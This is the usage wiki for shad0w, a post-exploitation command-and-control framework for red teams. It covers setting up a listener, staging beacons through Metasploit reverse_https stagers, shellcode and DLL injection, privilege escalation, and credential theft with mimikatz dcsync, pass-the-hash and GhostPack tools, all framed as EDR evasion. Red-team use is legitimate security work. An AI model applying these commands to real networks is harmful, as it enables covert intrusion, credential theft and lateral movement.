# Table of Contents

[Overview](https://github.com/bats3c/shad0w/wiki#overview)  
* [Requirements](https://github.com/bats3c/shad0w/wiki#requirements)  
* [Installation](https://github.com/bats3c/shad0w/wiki#installation)  
* [Starting shad0w](https://github.com/bats3c/shad0w/wiki#starting-shad0w)

[Setting Up the C2](https://github.com/bats3c/shad0w/wiki#setting-up-the-c2)  
* [Address](https://github.com/bats3c/shad0w/wiki#address-1)  
* [Port](https://github.com/bats3c/shad0w/wiki#port-1)  
* [Key](https://github.com/bats3c/shad0w/wiki#key)  
* [Certificate](https://github.com/bats3c/shad0w/wiki#certificate)  
* [Mirror](https://github.com/bats3c/shad0w/wiki#mirror)  
* [Debug Mode](https://github.com/bats3c/shad0w/wiki#debug-mode-1)  
* [Endpoint](https://github.com/bats3c/shad0w/wiki#endpoint)  
* [Example](https://github.com/bats3c/shad0w/wiki#example)

[Catching Meterpreter Callbacks](https://github.com/bats3c/shad0w/wiki#catching-meterpreter-callbacks)

[Interacting with Beacons](https://github.com/bats3c/shad0w/wiki#interacting-with-beacons)  
* [File System](https://github.com/bats3c/shad0w/wiki#file-system)  
* [Process Management](https://github.com/bats3c/shad0w/wiki#process-management)  
* [Privilege Escalation](https://github.com/bats3c/shad0w/wiki#privilege-escalation)  
* [In Memory Code Execution](https://github.com/bats3c/shad0w/wiki#in-memory-code-execution)  
* [SOCKS Proxy](https://github.com/bats3c/shad0w/wiki#socks-proxy)  
* [Unmanaged PowerShell](https://github.com/bats3c/shad0w/wiki#unmanaged-powershell)  
* [.NET Enumeration](https://github.com/bats3c/shad0w/wiki#net-enumeration)  
* [GhostPack](https://github.com/bats3c/shad0w/wiki#ghostpack)  
* [BloodHound](https://github.com/bats3c/shad0w/wiki#bloodhound)  
* [Mimikatz](https://github.com/bats3c/shad0w/wiki#mimikatz)  
* [Kill a Beacon](https://github.com/bats3c/shad0w/wiki#kill-a-beacon)
***

# Overview

Post exploitation is large part of a red team engagement. While many organizations begin to mature and start to deploy a wide range of sophisticated Endpoint Detection & Response (EDR) solutions onto their networks, it requires us as attackers to also mature. We need to upgrade our arsenal to give us the capabilities to successfully operate on advanced networks. This is why shad0w was built.

shad0w is a post exploitation framework that is designed to operate covertly on advanced networks, providing the operator with much greater control over their engagements. In the future, I will be working on implementing a teamserver and GUI clients along with some cool new features.

If you want to help with the development, feel free to make pull requests or DM me on twitter @_batsec_ or on Discord at the Porchetta Industries server on the shad0w channel.

### Requirements

shad0w is designed to be ran inside of Docker. This will make life easier for the operator as it has some very specific dependencies which are required for it to function correctly.

```
sudo apt install -y docker.io
sudo systemctl enable docker --now
docker
```

### Installation

In order for certain modules and scripts to run, shad0w must be installed in the /root/ directory.

```
cd /root/
git clone --recurse-submodules https://github.com/bats3c/shad0w.git  
cd shad0w  
sudo ./shad0w install
```

It takes about 10 minutes to build the Docker container. 

### Starting shad0w

Once the build is finished, you will be able to use the shad0w command. This command should be used to launch shad0w rather than running it manually via Docker.

```
shad0w --help
usage: shad0w [-h] {listen,beacon,update} ...

positional arguments:
  {listen,beacon,update}
                        shad0w C2 functions
    listen              Tell shad0w to listen for connections
    beacon              Tell shad0w to create a beacon
    update              Update shad0w

optional arguments:
  -h, --help            show this help message and exit
```

# Setting Up the C2

Each user must spin up their own C2 instance. This is done by using the `listen` argument when calling shad0w.

```
shad0w listen --help
usage: shad0w listen [-h] [-a ADDRESS] [-p PORT] [-k KEY] [-c CERT] [-m MIRROR] [-d] [-e ENDPOINT]

optional arguments:
  -h, --help            show this help message and exit
  -a ADDRESS, --address ADDRESS
                        Address shad0w will listen on (default will be 0.0.0.0)
  -p PORT, --port PORT  Port the C2 will bind to (default is 443)
  -k KEY, --key KEY     Private key for the HTTPS server
  -c CERT, --cert CERT  Certificate for the HTTPS server
  -m MIRROR, --mirror MIRROR
                        Website to mirror for if a client connects to the C2 via a web browser
  -d, --debug           Start debug mode
  -e ENDPOINT, --endpoint ENDPOINT
                        The endpoint shad0w modules will callback to
```

### Address

The IP address that the C2 will listen on. This option is set with the -a flag.

### Port

The port that the C2 will listen on. This option is set with the -p flag.

### Key

By using the -k flag, you are able to tell the C2 to use different keys. You are also able generate new defaults by running `make` in the `certs` directory.

### Certificate

By using the -c flag, you are able to tell the C2 to use different certificates. You are also able generate new defaults by running `make` in the `certs` directory.

### Mirror

The C2 provides the ability to live proxy a website. If connected to by a web browser, the C2 will proxy all content to and from the website its mirroring. This option is set with the -m flag.

### Debug Mode

This option is set with the -d flag.

### Endpoint

The first place the beacon will callback to. This can either be a redirector or the C2 depending on your tradecraft. This should be the same option you set for -H when creating a beacon. This option is set with the -e flag.

### Example

It takes about 10 seconds to compile fresh payloads for use with stagers and exploits.

```
shad0w listen -e 192.168.0.20

███████╗██╗  ██╗ █████╗ ██████╗  ██████╗ ██╗    ██╗
██╔════╝██║  ██║██╔══██╗██╔══██╗██╔═████╗██║    ██║
███████╗███████║███████║██║  ██║██║██╔██║██║ █╗ ██║
╚════██║██╔══██║██╔══██║██║  ██║████╔╝██║██║███╗██║
███████║██║  ██║██║  ██║██████╔╝╚██████╔╝╚███╔███╔╝
╚══════╝╚═╝  ╚═╝╚═╝  ╚═╝╚═════╝  ╚═════╝  ╚══╝╚══╝

[i] Starting HTTPS server (0.0.0.0:443)
shad0w ≫

No Active Beacon
```

# Catching Meterpreter Callbacks

Instead of rewriting every Metasploit exploit and auxiliary module, I figured the more sane option would be to add support for Metasploit stagers. This allows you to load a shad0w beacon instead of Meterpreter. Doing this only requires a couple of extra steps.

1. Make sure the LHOST and LPORT options point to the shad0w C2.
2. Disable the default Metasploit payload handler.
3. Set the exit function to none.
4. Set the StagerURILength. This is important so that the C2 will be able to identify a Meterpreter stager callback. It can be set to any value. but you must remember it.
5. It is only possible to stage a shad0w beacon over `reverse_https` stagers. The payload will need to be set to this.

```
msf6 > set DisablePayloadHandler true
msf6 > set EXITFUNC none
msf6 > set StagerURILength 1337
msf6 > set payload windows/x64/meterpreter/reverse_https
```

6. Set the MsfUriSize variable in shad0w to the same value as StagerURILength in Metasploit.

```
shad0w ≫ set -v MsfUriSize -d 1337
```

When the Metasploit module is ran, if it executes successfully you will be receive a shad0w beacon.

![run_exploit](https://blog.dylan.codes/content/images/2020/09/shad0w_msf_intergration.png)

![listener](http://blog.dylan.codes/content/images/2020/09/shad0w_msf_shad0w-2.png)

# Interacting with Beacons

Use `beacons` to list and interact with beacons.

![beacons](http://blog.dylan.codes/content/images/2020/09/shad0w_beacons_1.png)

Use the -i flag followed by a beacon number to interact with a particular beacon.

![interact](http://blog.dylan.codes/content/images/2020/09/shad0w_beacons_2.png)

When you interact with a beacon, a white bar at the bottom of the Terminal will appear containing information about the beacon.

![bar](http://blog.dylan.codes/content/images/2020/09/shad0w_bottom_bar-1.png)

Use `help` to show the available commands.

### File System

Shad0w uses Linux style commands to interact with a target's file system.

Use `ls` to list files in a directory.

![ls](http://blog.dylan.codes/content/images/2020/09/shad0w_ls-1.png)

Use `cd` to change the current directory.

![cd](http://blog.dylan.codes/content/images/2020/09/shad0w_cd.png)

Use `pwd` to print the current working directory and `rm` to delete files.

![rm](http://blog.dylan.codes/content/images/2020/09/shad0w_pwd_rm.png)

Use `mkdir` to create a new directory.

![mkdir](http://blog.dylan.codes/content/images/2020/09/shad0w_mkdir.png)

### Process Management

It is important once you have an active beacon that you are not confined to a single process. Shad0w allows you to list, migrate and spawn new beacons and processes.

Use `getpid` to show information about the current process a beacon is running in.

![getpid](http://blog.dylan.codes/content/images/2020/09/shad0w_getpid.png)

Use `ps` to show the current processes.

![ps](http://blog.dylan.codes/content/images/2020/09/shad0w_ps.png)

Use `migrate` with the -p flag and a process number to migrate the current beacon to a new process.

![migrate](http://blog.dylan.codes/content/images/2020/09/shad0w_migrate_2.png)

Use `binject` with the -p flag and a process number to inject a new copy of the current beacon into another process.

![binject](http://blog.dylan.codes/content/images/2020/09/shad0w_binject_2.png)

Use `shinject` and `dllinject` to inject both raw shellcode and DLLs into a process.

```
shad0w(SYSTEM@DC01) ≫ shinject -p 8725 -f shellcode.bin
shad0w(SYSTEM@DC01) ≫ dllinject -p 4267 -f yourfile.dll
```

### Privilege Escalation

Use `elevate` with the following flags for privilege escalation:  
* -l to list available exploits.  
* -c to check if the target is vulnerable to an exploit.  
* -u to use an exploit on a target.

![elevate](http://blog.dylan.codes/content/images/2020/09/shad0w_elevate.png)

### In Memory Code Execution

Use `execute` to execute .NET assemblies, DLLs, EXEs, JS, VBS or XSL files in memory.  
The file must be passed with the -f flag and any arguments with the -p flag.

![execute](http://blog.dylan.codes/content/images/2020/09/shad0w_execute.png)

### SOCKS Proxy

A slightly custom version of [SharpSocks](https://github.com/nettitude/SharpSocks) is currently used for SOCKS proxying.  
Use the -q flag to setup a quick SOCKS connection.

![socks](http://blog.dylan.codes/content/images/2020/09/shad0w_sharpsocks.png)

Using the `server` and `listen` arguments, it is possible to create much more complex SOCKS connection.

### Unmanaged PowerShell

Use `psh` for unmanaged PowerShell execution. This option is very flexible and allows you to perform a wide range of actions.

Use the -c flag to execute a single PowerShell query.

![psh](http://blog.dylan.codes/content/images/2020/09/shad0w_psh_c.png)

Use the -l flag to list the currently available modules.  
Additional modules can be added by placing them in the scripts directory and rebuilding shad0w.

![modules](http://blog.dylan.codes/content/images/2020/09/shad0w_psh_l.png)

Use the -m flag to import modules. This will host the modules on a random path on the C2. The module will then be downloaded and invoked before the command specified with the -c flag is executed.

![psh2](http://blog.dylan.codes/content/images/2020/09/shad0w_psh_m.png)

Use the -i flag to get information about modules.

### .NET Enumeration

Use `dotnet` to list the available .NET versions.

![dotnet](http://blog.dylan.codes/content/images/2020/09/shad0w_dotnet.png)

### GhostPack

There are modules for all of the [GhostPack](https://github.com/GhostPack) binaries:
* rubeus  
* safetykatz  
* seatbelt  
* sharpchrome  
* sharpdpapi  
* sharpdump  
* sharpup  
* sharpwmi

This will allows you to run them from a single command, without having to execute anything.

![rubeus](http://blog.dylan.codes/content/images/2020/09/shad0w_rubeus.png)

Using these modules, it is possible to perform a wide range of lateral movement techniques.

### BloodHound

There is BloodHound support via the `sharphound` command. Like all modules, it supports all the command line switches of the original program.

Once `sharphound` has run, use `download` to download the output.

![sharphound](http://blog.dylan.codes/content/images/2020/09/shad0w_bloodhound.png)

### Mimikatz

This option extends features even further allowing you to perform actions such as dcsync and pth.

![mimikatz](http://blog.dylan.codes/content/images/2020/09/shad0w_mimikatz_dcsync.png)

### Kill a Beacon

Use `die` to kill a beacon. You will receive a warning. When you provide the -y command the beacon will be killed.

![die](http://blog.dylan.codes/content/images/2020/09/shad0w_die.png)
